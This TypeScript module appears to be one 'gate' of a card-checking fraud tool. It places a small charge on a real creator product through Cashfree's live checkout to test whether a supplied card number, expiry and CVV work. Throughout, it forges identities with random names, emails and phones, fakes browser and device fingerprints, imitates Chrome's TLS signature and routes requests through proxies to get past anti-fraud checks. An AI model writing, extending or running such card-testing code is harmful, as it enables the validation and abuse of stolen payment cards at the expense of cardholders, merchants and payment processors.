import { randomUUID } from "node:crypto";
import { Impit } from "impit";
import type { GateModule } from "@/models/gate";
import { classifyPayment, responses } from "@/gates/cashfree/responses";

const payinUrl = "https://prod.api.cosmofeed.com/api/muneem/payin";
const checkoutOrigin = "https://api.cashfree.com";
const paymentUrl = `${checkoutOrigin}/checkout/api/checkouts/payments`;
const userAgent =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36";
const timeoutMs = 60_000;

function randomHex(length: number): string {
  const random = randomUUID().replace(/-/g, "").repeat(2);
  return random.slice(0, length);
}

function randomDigits(length: number): string {
  let out = "";
  for (let index = 0; index < length; index += 1) {
    out += String(Math.floor(Math.random() * 10));
  }
  return out;
}

function pick<T>(list: readonly T[]): T {
  return list[Math.floor(Math.random() * list.length)] as T;
}

const screens: readonly { readonly width: string; readonly height: string }[] = [
  { width: "1536", height: "864" },
  { width: "1920", height: "1080" },
  { width: "1366", height: "768" },
  { width: "1440", height: "900" },
  { width: "1600", height: "900" },
];

const timezones: readonly { readonly offset: string; readonly zone: string }[] = [
  { offset: "+05:30", zone: "Asia/Calcutta" },
  { offset: "-05:00", zone: "America/New_York" },
  { offset: "-08:00", zone: "America/Los_Angeles" },
  { offset: "+00:00", zone: "Europe/London" },
  { offset: "+01:00", zone: "Europe/Berlin" },
];

function buildDeviceData(deviceId: string): { readonly data: string; readonly id: string } {
  const screen = pick(screens);
  const timezone = pick(timezones);
  const sessionId = randomHex(32);
  const raw = {
    battery_percentage: `${(70 + Math.random() * 25).toFixed(2)}%`,
    browser_anti_finger_printing_extension: "NA",
    browser_hash: randomHex(64),
    browser_name: "GoogleChrome",
    browser_version: "159.0",
    canvas_device_fingerprint: randomHex(32),
    cookie_hash: randomHex(64),
    device_hash: deviceId,
    device_type: "Desktop",
    installed_plugins:
      "PDF Viewer, Chrome PDF Viewer, Chromium PDF Viewer, Microsoft Edge PDF Viewer, WebKit built-in PDF",
    internet_type: pick(["4g", "wifi", "ethernet"]),
    os_name: "Windows",
    os_version: pick(["Windows 10", "Windows 11"]),
    privacy_settings:
      '{"doNotTrack":false,"localStorageDisabled":false,"cookiesDisabled":true,"thirdPartyCookiesBlocked":true,"fingerprintingResistance":true}',
    region_language: "en-US",
    region_timezone: timezone.zone,
    region_timezone_offset: timezone.offset,
    screen_height: screen.height,
    screen_width: screen.width,
    session_id: sessionId,
    user_agent: userAgent,
    virtual_machine_detection: "NA",
    visitor_id: deviceId,
    web_rtc_ips: "NA",
    architecture: 255,
    audio_fingerprint: 100 + Math.random() * 40,
    sdk_version: 114,
    cookie_enabled: false,
    flash_or_java_detected: false,
    high_activity: true,
    installed_bots: false,
    is_dev_tool_open: false,
    private_browser: false,
    private_mode: false,
    tampering_detection: false,
    color_depth: "24",
    java_enabled: false,
    javascript_enabled: true,
  };
  return { data: Buffer.from(JSON.stringify(raw), "utf8").toString("base64"), id: deviceId };
}

const riskData = Buffer.from(JSON.stringify({ card_number_input_type: "user pasted" }), "utf8").toString("base64");

const cardHolders = ["Rahul Sarkar", "Test User", "John Smith", "Alex Morgan", "Chris Taylor"];
const emailDomains = ["gmail.com", "outlook.com", "yahoo.com"];

function digitString(length: number): string {
  let out = "";
  for (let index = 0; index < length; index += 1) {
    out += String(Math.floor(Math.random() * 10));
  }
  return out;
}

function randomEmail(): string {
  const domain = emailDomains[Math.floor(Math.random() * emailDomains.length)] as string;
  return `user${digitString(10)}@${domain}`;
}

function pickHolder(): string {
  return cardHolders[Math.floor(Math.random() * cardHolders.length)] as string;
}

function requestId(): string {
  const now = new Date();
  const pad = (value: number) => String(value).padStart(2, "0");
  const stamp = `${now.getFullYear()}${pad(now.getMonth() + 1)}${pad(now.getDate())}-${pad(now.getHours())}${pad(now.getMinutes())}${pad(now.getSeconds())}`;
  const suffix = randomUUID().replace(/-/g, "").slice(0, 6).toUpperCase();
  return `CH-${stamp}-${suffix}`;
}

function expYear2(year: number): string {
  const value = String(year);
  return value.length >= 2 ? value.slice(-2) : value.padStart(2, "0");
}

function expMonth2(month: number): string {
  return String(month).padStart(2, "0");
}

function payinBody(contact: { readonly email: string; readonly phone: string; readonly phoneDial: string }): Record<string, unknown> {
  return {
    productId: "68e4eb097442580013f8db2d",
    creatorId: "66ed1edb7ab4c100139a9f1d",
    referralCode: "",
    discountCode: "",
    discountCodeType: "",
    productType: "page",
    bookingData: {
      inputFields: [
        {
          _id: "bced7bea-dc21-44fc-a326-9b6034e87ef0",
          mandatory: true,
          status: 1,
          label: "Email",
          fieldName: "Email",
          value: contact.email,
          required: true,
          fieldType: "email",
          questionType: "text",
        },
        {
          _id: "68e55c1678871e001321d675",
          mandatory: true,
          status: 1,
          options: [],
          immutable: true,
          isAlwaysVisible: false,
          isVisible: true,
          requiresOTP: true,
          otpEnabled: false,
          fieldType: "phone",
          fieldName: "Phone number",
          value: contact.phone,
          data: {
            dialCode: "91",
            name: "India",
            countryCode: "in",
            format: "+.. .....-.....",
            phoneNumber: contact.phoneDial,
          },
          fieldVerified: false,
          otpStatus: "",
          countryCode: "+91",
        },
        {
          _id: "69d89405148db50012e37ee3",
          mandatory: true,
          status: 1,
          options: [{ text: "" }],
          immutable: false,
          isAlwaysVisible: false,
          isVisible: true,
          requiresOTP: false,
          otpEnabled: false,
          fieldType: "text",
          value: contact.email,
          fieldName: "Full Name",
          otpStatus: "",
          fieldVerified: false,
        },
        {
          _id: "69d8927e23d15200144d24e8",
          mandatory: true,
          status: 1,
          options: [{ text: "" }],
          immutable: false,
          isAlwaysVisible: false,
          isVisible: true,
          requiresOTP: false,
          otpEnabled: false,
          fieldType: "text",
          value: "NY",
          fieldName: "State",
          otpStatus: "",
          fieldVerified: false,
        },
      ],
      couponcode: "",
      bookingType: "page",
      amountPaid: 9,
      selectedQuantity: 1,
      gstState: "",
      gstIn: "",
      selectedProducts: [
        {
          lc: null,
          policies: {
            refund: {
              raiseRefundRequestDeadline: { status: false, durationUnit: "day" },
              hasPolicy: true,
              text: "policy",
            },
            fulfilment: { fulfilmentTimeUnit: "hour" },
          },
          courseIds: [],
          images: [],
          _id: "68e4eb097442580013f8db2e",
          productType: 1,
          priceType: 1,
          soldQuantity: 8413,
          link: null,
          custom: null,
          availableQuantity: null,
          price: 9,
          minPrice: 9,
          refundPolicy: "policy",
          suggestedPrice: 9,
          quantity: 1,
          addedToCart: true,
        },
      ],
      paymentProvider: "cashfree",
      timeFormat: "HH:mm",
      timeZone: "Asia/Calcutta",
      buyerRegion: "bharat",
      email: contact.email,
      phone: contact.phone,
      queryParams: { referrer: "https://superprofile.bio/vp/aios-reselling-masterclass" },
    },
    source: "",
    oneClickCheckout: false,
  };
}

type PayinResponse = {
  readonly status?: unknown;
  readonly data?: { readonly payment_session_id?: unknown };
};

type SessionResult = { readonly sessionId: string } | { readonly error: string };

function createClient(proxyUrl: string | undefined): {
  fetch: (url: string, init: RequestInit) => Promise<{ status: number; body: string }>;
} {
  const client = new Impit({
    browser: "chrome",
    proxyUrl,
    timeout: timeoutMs,
    ignoreTlsErrors: true,
  });
  return {
    async fetch(url, init) {
      const headers: Record<string, string> = {};
      if (init.headers) {
        for (const [key, value] of new Headers(init.headers).entries()) {
          headers[key] = value;
        }
      }
      const response = await client.fetch(url, {
        method: (init.method ?? "GET") as "GET" | "POST" | "PUT",
        headers,
        body: init.body as string | undefined,
      });
      return { status: response.status, body: await response.text() };
    },
  };
}

async function createSession(
  http: (url: string, init: RequestInit) => Promise<{ status: number; body: string }>,
  contact: { readonly email: string; readonly phone: string; readonly phoneDial: string },
): Promise<SessionResult> {
  const payin = await http(payinUrl, {
    method: "POST",
    headers: {
      accept: "*/*",
      "accept-language": "en-US,en;q=0.9",
      "content-type": "application/json",
      origin: "https://superprofile.bio",
      referer: "https://superprofile.bio/",
      "user-agent": userAgent,
      "cosmofeed-request-id": randomUUID(),
    },
    body: JSON.stringify(payinBody(contact)),
  });
  if (payin.status >= 400) {
    return { error: `Payin failed (${payin.status})` };
  }
  let parsed: PayinResponse;
  try {
    parsed = JSON.parse(payin.body) as PayinResponse;
  } catch {
    return { error: "Invalid payin response" };
  }
  if (parsed.status !== true) {
    return { error: "Payin rejected" };
  }
  const sessionId = parsed.data?.payment_session_id;
  if (typeof sessionId !== "string" || !sessionId) {
    return { error: "Session id missing" };
  }
  return { sessionId };
}

export const gate: GateModule = {
  command: "cfr",
  category: "charge",
  async check({ card, parsedProxy }) {
    const http = createClient(parsedProxy?.url).fetch;
    try {
      const contact = {
        email: randomEmail(),
        phone: `6${randomDigits(9)}`,
        phoneDial: `+916${randomDigits(9)}`,
      };
      const device = buildDeviceData(randomHex(32));
      const session = await createSession(http, contact);
      if ("error" in session) {
        return responses.error(session.error);
      }

      const holder = pickHolder();
      const body = {
        payment_method: {
          card: {
            channel: "post",
            card_number: card.number,
            card_holder_name: holder,
            card_expiry_mm: expMonth2(card.month),
            card_expiry_yy: expYear2(card.year),
            card_cvv: card.cvv,
            zip_code: "10081",
            country: "United States",
            country_code: "US",
            address_line_one: "hdh dkjf",
            city: "New York",
            state: "New York",
            state_code: "NY",
          },
        },
        save_instrument: false,
        risk_data: riskData,
        reward_ids: [],
        user_agent: userAgent,
      };

      const payment = await http(paymentUrl, {
        method: "POST",
        headers: {
          accept: "*/*",
          "accept-language": "en-US,en;q=0.9",
          "cache-control": "no-cache",
          "content-type": "application/json",
          origin: checkoutOrigin,
          pragma: "no-cache",
          referer: `${checkoutOrigin}/checkout/payment-method/card`,
          "sec-fetch-dest": "empty",
          "sec-fetch-mode": "cors",
          "sec-fetch-site": "same-origin",
          "user-agent": userAgent,
          "x-chxs-id": session.sessionId,
          "x-client-device": "desktop",
          "x-client-rendering-type": "iframe",
          "x-device-data": device.data,
          "x-device-id": device.id,
          "x-request-id": requestId(),
        },
        body: JSON.stringify(body),
      });

      return classifyPayment(payment.status, payment.body);
    } catch (error) {
      const message = error instanceof Error ? error.message : "Gate request failed";
      return responses.error(message);
    }
  },
};
